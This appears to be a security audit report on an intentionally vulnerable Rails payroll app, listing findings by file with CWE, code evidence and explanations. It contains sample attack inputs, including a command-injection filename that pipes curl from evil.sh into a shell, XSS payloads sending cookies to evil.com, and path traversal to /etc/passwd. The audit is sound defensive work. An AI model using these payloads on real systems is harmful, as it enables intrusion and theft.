
## Dockerfile

### [LOW] Container runs as root user
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The Dockerfile never declares a `USER` directive, so the application container and all of its processes run as `root`. If an attacker achieves code execution inside the container (e.g., via a vulnerability in the Ruby application or one of its gems), they run with root privileges inside the container, which facilitates privilege escalation, tampering with the filesystem, and — if additional container hardening (user namespace remapping, dropping capabilities) is absent on the host — easier breakout toward the host. Adding a dedicated non-root user and `USER` directive mitigates this.

_No other vulnerabilities found._ (Note: `ADD . /myapp` copies the entire build context, which risks baking secrets such as `.env` files into the image if `.dockerignore` is not configured, but no such file is shown here, so this is not reported as a confirmed finding.)

## app/controllers/admin_controller.rb

### [CRITICAL] Authorization bypass via conditional `before_action` on `admin_id`
- **File**: `app/controllers/admin_controller.rb:3` (with `:75-77`)
- **CWE**: CWE-862
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The admin authorization check (`administrative`) is only executed when `params[:admin_id] != "1"`. An attacker simply supplies `admin_id=1` in the request (e.g., `GET /admin/get_all_users?admin_id=1` or `POST /admin/update_user?admin_id=1`) and the `before_action` is skipped entirely, granting unauthenticated/non-admin users access to privileged actions: listing all users, updating arbitrary users, deleting users, and viewing analytics. The authorization decision is driven by an attacker-controlled parameter, completely defeating access control.

### [HIGH] Mass assignment allows privilege escalation to admin
- **File**: `app/controllers/admin_controller.rb:39-45`
- **CWE**: CWE-915
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

# Filter out password fields if blank to avoid validation errors
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
```
- **Explanation**: The controller deliberately bypasses strong parameters (`to_unsafe_h`) and passes all `params[:user]` attributes directly to `user.update`. Combined with the authorization bypass above (or any non-admin who reaches this action), an attacker can submit `user[admin]=true` to escalate any account to administrator, or overwrite other sensitive attributes such as `email` (account takeover via password reset) or password fields.

### [HIGH] SQL injection via attacker-controlled column names in analytics
- **File**: `app/controllers/admin_controller.rb:13-17`
- **CWE**: CWE-89
- **Evidence**:
```ruby
fields = custom_fields.join(",")
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
```
and
```ruby
def custom_fields
  params.require(:field).keys
end
```
- **Explanation**: `fields` is built by joining the raw keys of `params[:field]` (fully attacker-controlled, e.g. `field[*]=...`) and is interpolated into the SQL `SELECT` clause inside `Analytics.hits_by_ip`. A request such as `?field[1 FROM analytics;--]=x` injects arbitrary SQL into the query, enabling data exfiltration from the database (e.g., dumping password hashes) or destructive statements depending on the adapter.

### [MEDIUM] Unauthenticated disclosure of user data via `get_user`
- **File**: `app/controllers/admin_controller.rb:3,27-31`
- **CWE**: CWE-200
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def get_user
  @user = User.find_by_id(params[:admin_id].to_s)
  arr = ["true", "false"]
  @admin_select = @user.admin ? arr : arr.reverse
end
```
- **Explanation**: `get_user` is explicitly excluded from the `administrative` authorization check and is not replaced by any other authentication/authorization filter. Any unauthenticated user can enumerate `admin_id` values and retrieve user records (the view renders the user's data, including whether the account is an admin), exposing sensitive account information such as email and privilege level.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Unauthenticated API access via `skip_before_action :authenticated`
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```
skip_before_action :authenticated
```
- **Explanation**: The controller explicitly skips the global `authenticated` before_action, so every endpoint in this API controller (`show`, `index`) is reachable by unauthenticated users. Combined with the dynamic model lookup below, any anonymous attacker can read arbitrary records from the application's database, completely bypassing authentication and authorization.

### [CRITICAL] Unsafe constantization of user-controlled parameter (arbitrary class instantiation)
- **File**: `app/controllers/api/v1/mobile_controller.rb:10` (also line 17)
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code, 'Unsafe Reflection')
- **Evidence**:
```
model = params[:class].classify.constantize
respond_with model.find(params[:id]).to_json
```
- **Explanation**: `params[:class]` is fully attacker-controlled and passed to `classify.constantize`, allowing an attacker to instantiate **any class in the application** (e.g., `User`, `Admin`, or even non-ActiveRecord classes). With `User` this dumps any user record (including password digests, tokens, PII) via `model.find(params[:id]).to_json`. Instantiating unexpected classes can also trigger side effects or errors exploitable for DoS. The class name must be whitelisted (e.g., `params[:class].classify.constantize if %w[Product Category].include?(params[:class])`).

### [HIGH] Broken access control: bulk data exposure via `model.all` without authorization
- **File**: `app/controllers/api/v1/mobile_controller.rb:17-18`
- **CWE**: CWE-862 (Missing Authorization) / CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```
model = params[:class].classify.constantize
respond_with model.all.to_json
```
- **Explanation**: The `index` action serializes **every record** of the attacker-chosen model to JSON with no scoping to the current user and no pagination. An anonymous attacker (due to the skipped authentication) can exfiltrate the entire contents of any table (users, orders, messages, etc.) in a single request.

### [MEDIUM] Ineffective access-control guard: `mobile_request?` filter never blocks requests
- **File**: `app/controllers/api/v1/mobile_controller.rb:4,26-32`
- **CWE**: CWE-285 (Improper Authorization)
- **Evidence**:
```
before_action :mobile_request?

def mobile_request?
  if session[:mobile_param]
    session[:mobile_param] == "1"
  else
    request.user_agent =~ /ios|android/i
  end
end
```
- **Explanation**: The method is registered as a `before_action` but only returns a boolean; it never calls `head :forbidden` / `redirect_to`, so it cannot actually restrict anything. Moreover, the "protection" is trivially bypassable: any client can send a mobile `User-Agent` header (e.g., `curl -A "ios"`) or set `session[:mobile_param] = "1"`. If this gate is intended to restrict the API to mobile clients, it provides no real security boundary — attackers can trivially satisfy it while exploiting the unauthenticated data exposure above.

## app/controllers/application_controller.rb

### [HIGH] CSRF protection disabled application-wide
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
# Prevent CSRF attacks by raising an exception.
# For APIs, you may want to use :null_session instead.
#protect_from_forgery with: :exception
```
- **Explanation**: `protect_from_forgery` is commented out, so no CSRF token verification is performed for any state-changing request in the application. An attacker can host a page that auto-submits a form or issues a request to the application while the victim is authenticated (session cookie or `auth_token` cookie is sent automatically), performing actions such as changing the victim's email/password, transferring funds, or modifying payroll/retirement data on the victim's behalf. Impact is full account action forgery.

### [MEDIUM] Host header injection into mailer URL options
- **File**: `app/controllers/application_controller.rb:14-15`
- **CWE**: CWE-20
- **Evidence**:
```
ActionMailer::Base.default_url_options[:protocol] = request.protocol
ActionMailer::Base.default_url_options[:host]     = request.host_with_port
```
- **Explanation**: The mailer's base URL is built from the attacker-controlled `Host` header of the incoming request (and `X-Forwarded-Proto` for the protocol). An attacker sends a request with `Host: evil.example.com`; the value is persisted in the global `ActionMailer::Base.default_url_options`. Any email subsequently generated (e.g., password reset, invitation) will contain links pointing to `evil.example.com`. A victim clicking a password-reset link leaks the reset token to the attacker's server, enabling account takeover (password reset poisoning).

### [MEDIUM] `sanitize_font` is a no-op, enabling CSS injection
- **File**: `app/controllers/application_controller.rb:58-60`
- **CWE**: CWE-79
- **Evidence**:
```
def sanitize_font(css)
  css
end
```
- **Explanation**: The helper is exposed as a helper method (line 4) and is presumably used to sanitize user-supplied CSS (e.g., font styles rendered in views), but it returns the input completely unmodified. An attacker who can control the "font" input can inject arbitrary CSS, e.g. `font-family: '</style><script>alert(document.cookie)</script>'` or CSS exfiltration payloads such as `background: url(//attacker.com?leak=...)`. Depending on the rendering context this leads to stored XSS (cookie/session theft) or data exfiltration via CSS-based side channels.

## app/controllers/benefit_forms_controller.rb

### [HIGH] Arbitrary file read via path traversal in download
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: The `name` parameter is taken directly from user input and passed to `send_file` with no sanitization or path restriction. An attacker authenticated as any user can request e.g. `/benefit_forms/download?name=../../../../../../etc/passwd&type=File` (or `../../config/database.yml`, `../../config/master.key`) and read arbitrary files on the server with the application's privileges. The `rescue` only catches errors, not successful reads, so traversal to any readable file works. Additionally, there is no authorization check tying the requested file to `current_user`, so this also breaks access control between users (CWE-862).

### [HIGH] Unsafe constantization of user-controlled parameter
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470
- **Evidence**:
```ruby
file = params[:type].constantize.new(path)
```
- **Explanation**: `params[:type]` is fully attacker-controlled and passed to `constantize`, allowing an attacker to instantiate any class loadable in the application (and any class reachable via namespacing, e.g. `Object`, `Net::HTTP`, `OpenSSL::PKey::RSA`, etc.) with an arbitrary constructor argument. Depending on available classes this can be escalated to SSRF (e.g. `Net::HTTP.new("internal-host")`), object injection, or unexpected object instantiation leading to denial of service or information disclosure. The allowed values should be an explicit whitelist (e.g. `{"pdf" => "File", ...}`).

### [MEDIUM] User-uploaded files stored in the publicly served directory
- **File**: `app/controllers/benefit_forms_controller.rb:70-71`
- **CWE**: CWE-552
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
@uploaded_files = Dir.glob("#{data_path}/*").reject { |f| File.directory?(f) || File.basename(f) == '.gitkeep' }.map do |file|
```
- **Explanation**: Uploaded benefit documents (PDFs of potentially sensitive personal/HR data) are stored under `Rails.root.join("public", "data")`, which is served directly and unauthenticated by the web server. Any unauthenticated user who can guess or enumerate a filename can download other users' benefit documents directly via `/data/<filename>`, bypassing the controller entirely. Uploads should be stored outside the public root and served through an authorized controller action.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure deserialization of user-controlled input via `Marshal.load`
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `user` parameter is attacker-controlled and passed directly to `Marshal.load` after base64 decoding. Ruby's `Marshal.load` on untrusted data enables remote code execution via gadget chains (e.g., deserialization gadgets available in Rails/active-support). An attacker can craft a serialized payload that executes arbitrary code when the endpoint is hit — no authentication is required since `authenticated` is skipped for this controller. This alone is a full application compromise.

### [CRITICAL] Predictable, forgeable password reset tokens allow account takeover
- **File**: `app/controllers/password_resets_controller.rb:47-50`
- **CWE**: CWE-341 (also CWE-327, CWE-640)
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is simply the user's ID concatenated with the unsalted MD5 hash of their (typically public) email address. Both components are known or guessable by anyone — an attacker can compute the token for any target account without ever triggering an email. Combined with the unauthenticated `reset_password` action, this allows complete account takeover of any user. Additionally, tokens never expire and are not single-use or invalidated after use, so a once-issued/derived token remains valid indefinitely.

### [HIGH] Reflected XSS via `html_safe` on attacker-controlled parameter
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The `email` parameter is interpolated into the flash message and explicitly marked `html_safe`, bypassing Rails' output escaping. An attacker can send a victim a link such as `/forgot_password?email=<script>document.location='https://evil.com/?c='+document.cookie</script>`; when the flash message renders, the script executes in the victim's session context, enabling cookie theft, session hijacking, or phishing.

### [LOW] User enumeration via differential responses in password reset flow
- **File**: `app/controllers/password_resets_controller.rb:30-37`
- **CWE**: CWE-204
- **Evidence**:
```ruby
if @user && password_reset_mailer(@user)
  flash[:success] = "Password reset email sent to #{params[:email]}"
  ...
else
  flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The success and error branches differ based on whether the submitted email exists in the database, allowing an attacker to enumerate valid registered email addresses (useful for the token-forgery attack above and credential-stuffing campaigns). A uniform response regardless of account existence would mitigate this.

## app/controllers/pay_controller.rb

### [HIGH] Insecure Direct Object Reference – any user can delete any payroll record
- **File**: `app/controllers/pay_controller.rb:28-30`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```ruby
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
```
- **Explanation**: The record is looked up solely by the attacker-supplied `params[:id]` with no check that it belongs to `current_user` (unlike `update_dd_info`, which scopes to `current_user.id`). Any authenticated user can delete another user's direct-deposit record by iterating over IDs, causing denial of service to victims' payroll setup and potential payroll disruption.

### [HIGH] Decryption oracle exposing decrypted bank account numbers without authorization
- **File**: `app/controllers/pay_controller.rb:38-41`
- **CWE**: CWE-200 (Exposure of Sensitive Information) / CWE-327-related crypto misuse
- **Evidence**:
```ruby
def decrypted_bank_acct_num
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
  end
end
```
- **Explanation**: This endpoint decrypts any ciphertext supplied by the client and returns the plaintext with no ownership or authorization check. Combined with the `show` action (line 24), which returns `current_user.pay.as_json` including the stored (encrypted) account number, an attacker can: (1) read their own encrypted value from `show`, (2) submit any ciphertext — including other users' encrypted bank account numbers obtained via any leak, DB dump, or IDOR elsewhere — to this endpoint and receive the plaintext. This turns the encryption of bank account numbers at rest into a reversible, attacker-accessible service and defeats the purpose of encrypting sensitive values.

### [MEDIUM] Full bank account and routing numbers returned in JSON API response
- **File**: `app/controllers/pay_controller.rb:22-25`
- **CWE**: CWE-359 (Exposure of Private Personal Information) / CWE-200
- **Evidence**:
```ruby
def show
 respond_to do |format|
   format.json { render json: {user: current_user.pay.as_json} }
 end
end
```
- **Explanation**: `as_json` serializes all model attributes, including `bank_account_num` and `bank_routing_num`, over the wire in plaintext JSON. Full bank account numbers should never be returned to the client; they should be masked (e.g., `*****1234`) with reveal-through-decryption restricted to authorized flows. Any XSS, network interception, logging middleware, or browser cache on this endpoint leaks the victim's complete banking details.

## app/controllers/sessions_controller.rb

### [MEDIUM] Open Redirect via unvalidated `url` parameter
- **File**: `app/controllers/sessions_controller.rb:12` (used at line 26)
- **CWE**: CWE-601
- **Evidence**:
```ruby
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: The `url` parameter is taken directly from user input and passed to `redirect_to` without any validation that it is a local/internal path. An attacker can craft a link such as `https://app.example.com/sessions/new?url=https://evil.example.com/phish` (or an absolute URL like `//evil.com`). Because the redirect only happens *after* successful authentication, the victim is sent to the attacker-controlled site right after logging in, making this an effective phishing vector (user believes they just logged into the legitimate site). The `new` action also passes this value through (`@url = params[:url]`), typically rendering it into a hidden field, so the poisoned URL propagates into the POST that triggers the redirect. Impact: credential-phishing, open-redirect abuse, and laundering of malicious links through a trusted domain.

### [LOW] Reflected internal error message to unauthenticated users
- **File**: `app/controllers/sessions_controller.rb:28`
- **CWE**: CWE-209
- **Evidence**:
```ruby
rescue RuntimeError => e
  # don't do ANYTHING
end
...
else
  flash[:error] = e.message
  render "sessions/new"
```
- **Explanation**: The raw exception message from `User.authenticate` is surfaced directly to the end user via `flash[:error]`. If authentication internals raise errors containing implementation details (database errors, enum values, internal messages distinguishing "user not found" vs. "bad password"), an unauthenticated attacker can use these differences to enumerate valid email accounts and fingerprint backend behavior. Additionally, if no exception is raised but authentication simply returns `nil`, `e` is `nil` and this line raises a `NoMethodError`, turning a failed login into a 500 error — an availability/robustness weakness in the authentication path.

## app/controllers/tutorials_controller.rb

### [HIGH] ReDoS via catastrophic backtracking in username validation
- **File**: `app/controllers/tutorials_controller.rb`:57
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```
  def redos_username
    username = params[:username]
    ...
    username_pattern = /^(a+)+$/
    ...
    is_valid = username =~ username_pattern
```
- **Explanation**: The endpoint takes attacker-controlled `params[:username]` and matches it against the canonical nested-quantifier pattern `(a+)+`, which exhibits exponential backtracking on non-matching input (e.g. `"a"*30 + "!"`). Because lines 3–4 (`skip_before_action :authenticated`) make this endpoint reachable **without authentication**, an attacker can trivially burn CPU: even though Rails 8's `Regexp.timeout` (1s) prevents an infinite hang, each request still consumes up to a full second of CPU. A trivial scripted loop (a handful of concurrent requests) multiplies this into a serious denial-of-service, starving worker threads/dynamos and blocking legitimate traffic — a classic amplification attack where a cheap request costs the server expensive computation.

### [MEDIUM] ReDoS via ambiguous email regex with nested quantifiers
- **File**: `app/controllers/tutorials_controller.rb`:23
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```
    email = params[:email]
    ...
    email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
    ...
    is_valid = email =~ email_pattern
```
- **Explanation**: The user-supplied `params[:email]` is matched against a regex with overlapping, ambiguous quantifier groups (`([a-zA-Z0-9_\-\.]+)` and `(([a-zA-Z0-9\-]+\.)+)` followed by `([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)`). Input such as a long local part followed by a long dotted domain that fails only at the final anchor forces severe backtracking. Combined with the `skip_before_action :authenticated` on line 4, unauthenticated attackers can repeatedly trigger near-timeout regex evaluations (up to the 1-second `Regexp.timeout` per request), consuming server CPU and degrading availability. The `redos_email_safe` action in the same file (line 89, using `URI::MailTo::EMAIL_REGEXP`) shows the correct fix; this endpoint should use the same safe pattern.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The `id` parameter is interpolated directly into the SQL WHERE clause with no parameterization or sanitization. An attacker can send `user[id] = ' OR 1=1 --` (or any arbitrary SQL) to bypass the lookup, extract or manipulate data via UNION/error-based payloads, or match an arbitrary victim's record. Combined with the missing authorization check in `update` (see below), injecting a victim's ID lets the attacker load another user's record and then modify it. Impact: full database read/write in the worst case, and account takeover when chained with the IDOR.

### [CRITICAL] Mass assignment via unpermitted strong parameters (`permit!`)
- **File**: `app/controllers/users_controller.rb:50`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `permit!` marks every parameter as permitted, so in `create` an attacker can submit any attribute on the `User` model, e.g. `user[admin]=true` during signup, escalating directly to administrator privileges at registration time. Any sensitive/protected column (role, admin flag, etc.) is attacker-controllable. The `update` path is also affected because `user_params_without_password` explicitly permits `:admin`, allowing a normal user to set themselves as admin (see next finding).

### [HIGH] Broken access control / IDOR — any user can update any account
- **File**: `app/controllers/users_controller.rb:26-36`
- **CWE**: CWE-639 (also CWE-862)
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
  if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
    user.password = params[:user][:password]
  end
```
- **Explanation**: The `update` action never verifies that the targeted user record belongs to `current_user` (no ownership or admin check). An authenticated attacker simply supplies `user[id]=<victim_id>` along with new field values — including `admin=true` (permitted by `user_params_without_password`) and a new `password`/`password_confirmation` — to overwrite another user's profile, elevate privileges, or reset the victim's password without knowing the current one (no re-authentication is required for password changes). Impact: full account takeover of arbitrary users and privilege escalation.

### [MEDIUM] Password change without verifying current password
- **File**: `app/controllers/users_controller.rb:33-35`
- **CWE**: CWE-620
- **Evidence**:
```ruby
if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
  user.password = params[:user][:password]
end
```
- **Explanation**: Changing a password only requires knowing the target user ID; the current password is never re-checked. In combination with the IDOR above (or in any session where the attacker briefly has access, e.g. an unattended workstation), an attacker can silently take over the account. Even standalone, this weakens account security by allowing password changes from any authenticated session without identity re-verification.

## app/controllers/work_info_controller.rb

### [HIGH] Insecure Direct Object Reference — any user's work info accessible via user_id parameter
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639
- **Evidence**:
```
def index
  @user = User.find_by(id: params[:user_id])
  if !(@user) || @user.admin
    flash[:error] = "Sorry, no user with that user id exists"
    redirect_to home_dashboard_index_path
  end
end
```
- **Explanation**: The controller loads the user record directly from the attacker-controlled `params[:user_id]` without verifying that it matches the currently authenticated user (e.g., `current_user`). Any authenticated user can enumerate or guess `user_id` values and view the work information (salary, SSN, etc. in the corresponding view) of any other non-admin user, including other employees. The only restriction is that admin accounts are blocked, which does not prevent horizontal privilege escalation between regular users. The fix is to scope the lookup to the session's user (e.g., `User.find_by(id: current_user.id)`) or enforce an authorization check such as `authorize!` / comparing `@user.id == current_user.id`.

## app/models/benefits.rb

### [HIGH] Path traversal via unsanitized upload filename
- **File**: `app/models/benefits.rb:6-8`
- **CWE**: CWE-22
- **Evidence**:
```ruby
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: `file.original_filename` comes from user-controlled multipart upload headers and is interpolated directly into the file path without sanitization. An attacker can supply a filename like `../../config/initializers/evil.rb` or `../../../etc/cron.d/payload`, causing the uploaded content to be written to arbitrary locations on the server writable by the app user. Writing into `public/` or the Rails autoload paths can lead directly to remote code execution (e.g., overwriting an initializer or a publicly served executable file).

### [CRITICAL] OS command injection in backup via system()
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```ruby
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: The shell command string is built by interpolating `full_file_name` and `file.original_filename`, both derived from the attacker-controlled upload filename, and executed with `system` (a shell). A filename such as `x; curl http://evil.sh | sh; #` (or backticks/`$(...)`) results in arbitrary command execution on the server as the application user. Since the filename is fully attacker-supplied and no quoting/escaping is applied, this is trivially exploitable remote code execution. Even ignoring injection, unquoted paths with spaces would also break the command. Use `Array#shelljoin`/`Shellwords.escape`, or better, `FileUtils.cp`, which avoids a shell entirely.

### [LOW] World-readable uploaded files stored under public/
- **File**: `app/models/benefits.rb:5`
- **CWE**: CWE-732
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
```
- **Explanation**: Uploaded files are written to `public/data`, which is served directly by the web server without any authentication. Any file an attacker (or legitimate user) uploads becomes publicly downloadable at `/data/<filename>`, potentially leaking sensitive content. Combined with the path traversal above, files can also be planted in the webroot. Store uploads outside `public/` and serve them through authenticated controllers if access control is required.

## app/models/user.rb

### [HIGH] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:55`
- **CWE**: CWE-328 (Use of Weak Hash) / CWE-916 (Insufficient Password Hashing)
- **Evidence**:
```
def hash_password
  if will_save_change_to_password?
    self.password = Digest::MD5.hexdigest(self.password)
  end
end
```
- **Explanation**: Passwords are stored as a plain, unsalted MD5 digest. MD5 is cryptographically broken and can be brute-forced at billions of guesses per second on commodity GPUs; the lack of a per-user salt means identical passwords produce identical hashes and the entire database is vulnerable to fast precomputed/rainbow-table attacks. Any database leak (SQLi, backup exposure) leads to near-total password recovery. A memory-hard KDF such as bcrypt, scrypt, or Argon2 should be used instead. The same flaw appears in the authentication check at line 45 (`user.password == Digest::MD5.hexdigest(password)`).

### [MEDIUM] User enumeration via distinguishable authentication errors
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204 (Observable Response Discrepancy)
- **Evidence**:
```
user = find_by_email(email)
raise "#{email} doesn't exist!" if !(user)
```
- **Explanation**: When the supplied email does not correspond to an account, the code raises an error explicitly stating the email "doesn't exist!", while an existing email with a wrong password raises "Incorrect Password!". An attacker can iterate over a list of emails and use the differing error messages to enumerate valid registered accounts, which enables targeted credential stuffing, phishing, and password spraying against known-valid identities. Authentication should return a single generic "invalid email or password" failure for both cases (and ideally consume comparable time in both branches).

### [LOW] Weak minimum password length
- **File**: `app/models/user.rb:7`
- **CWE**: CWE-521 (Weak Password Requirements)
- **Evidence**:
```
validates :password, presence: true,
                     confirmation: true,
                     length: {within: 6..40},
```
- **Explanation**: Passwords as short as 6 characters are accepted, which combined with the fast unsalted MD5 hashing makes offline cracking trivial even for short passwords. Current guidance (NIST SP 800-63B) recommends a minimum of 8+ characters; this weakness amplifies the impact of the MD5 hashing flaw.

## app/models/work_info.rb

### [HIGH] Sensitive data (SSN) stored in plaintext — encryption callback disabled
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312 (Cleartext Storage of Sensitive Information)
- **Evidence**:
```ruby
  #before_save :encrypt_ssn
```
- **Explanation**: The `before_save :encrypt_ssn` hook is commented out, so `encrypt_ssn` is never invoked. The raw SSN is persisted in the `SSN` column in cleartext (`self.SSN = nil` at line 18 never runs), while `encrypted_ssn` remains empty. Any attacker with database read access (SQL injection elsewhere, leaked DB backup, compromised DB user, log/dump exposure) obtains every employee's full SSN directly. The `last_four` helper even acknowledges this ("We should probably use this") but masking only the last four digits does not protect the stored value.

### [MEDIUM] Hardcoded, globally shared encryption key for all records
- **File**: `app/models/work_info.rb:29-32`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```ruby
  def key
    raise "Key Missing" unless KEY.present?
    KEY
  end
```
- **Explanation**: The encryption key comes from a single global constant `KEY` (a hardcoded secret in the codebase/config), shared by every user's SSN ciphertext, and only the first 32 bytes are used (`aes.key = key[0..31]`). Anyone who obtains the source, a repository checkout, or a config leak holds the decryption key for **all** SSNs in the database; there is no per-user or per-record key derivation. Because the key never rotates, compromise of the source permanently compromises all encrypted PII.

### [MEDIUM] AES-CBC without integrity protection (malleable ciphertext / padding oracle)
- **File**: `app/models/work_info.rb:21-27`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm) / CWE-353 (Missing Integrity Check)
- **Evidence**:
```ruby
  def decrypt_ssn
    aes = OpenSSL::Cipher.new(cipher_type)
    aes.decrypt
    aes.key = key[0..31]
    aes.iv = iv if iv != nil
    aes.update(self.encrypted_ssn) + aes.final
  end
```
- **Explanation**: `decrypt_ssn` uses AES-256-CBC with no MAC (no HMAC/AEAD such as AES-GCM). An attacker with write access to the `encrypted_ssn` column (e.g., via SQL injection) can flip bits in the ciphertext to predictably alter decrypted plaintext bytes (CBC bit-flipping), or perform a padding-oracle attack if the application distinguishes `aes.final` padding errors from other failures when rendering `last_four`. Decrypting attacker-tampered ciphertext can also crash the request (`OpenSSL::Cipher::CipherError`), enabling a denial-of-service against the SSN display feature.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled first name
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `current_user.first_name` is user-supplied data (set at registration or via account/profile update). Calling `.html_safe` marks it as trusted, bypassing Rails' automatic ERB output escaping, so any HTML or JavaScript embedded in the first name is rendered verbatim in the header of every page the user visits. An attacker who registers/updates their account with a first name such as `<img src=x onerror="fetch('https://evil.com/?c='+document.cookie)">` achieves stored/persistent JavaScript execution in their own session, and — since the header renders for any user whose name can be set by another party (e.g., admin-managed accounts, profile fields visible cross-user in the app) — can steal session cookies, hijack sessions, or perform actions as the victim. The fix is to remove `.html_safe` and let ERB escape the value.

## app/views/sessions/new.html.erb

### [HIGH] DOM-based XSS via location.hash written with document.write
- **File**: `app/views/sessions/new.html.erb:84-89`
- **CWE**: CWE-79
- **Evidence**:
```erb
<script>
  // support for multiple languages coming soon!
  try {
    var hashParam = location.hash.split("#")[1];
    if (hashParam) {
      var paramName = hashParam.split('=')[0];
      var paramValue = decodeURIComponent(hashParam.split('=')[1]);
      // VULNERABLE: Directly writing user input to DOM
      document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
    }
  } catch(err) {
    // Silently fail
  }
</script>
```
- **Explanation**: The fragment portion of the URL (`location.hash`) is fully attacker-controlled and is never sanitized or encoded. The value after `#` is decoded with `decodeURIComponent` and concatenated directly into an HTML string passed to `document.write`, causing the browser to parse and execute it as HTML/JavaScript. An attacker can craft a link such as:

  `https://<host>/sessions/new#lang=<img src=x onerror=alert(document.cookie)>`

  and send it to a victim. When the victim visits the login page, the injected payload executes in the context of the application origin, allowing the attacker to steal session cookies (if not `HttpOnly`), perform actions on behalf of the logged-in user, deface the login page to phish credentials (e.g., inject a fake form posting to an attacker server), or redirect the victim to a malicious site. Because the payload lives in the URL fragment, it is not sent to the server, evading server-side logging and filtering. The `try/catch` does not mitigate anything — it only suppresses errors. The fix is to never inject untrusted data via `document.write`; use `textContent` or a strict allowlist/encoding before insertion.

## config/initializers/constants.rb

### [HIGH] Hardcoded cryptographic salt and IV in source code
- **File**: `config/initializers/constants.rb:2-4`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"

RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
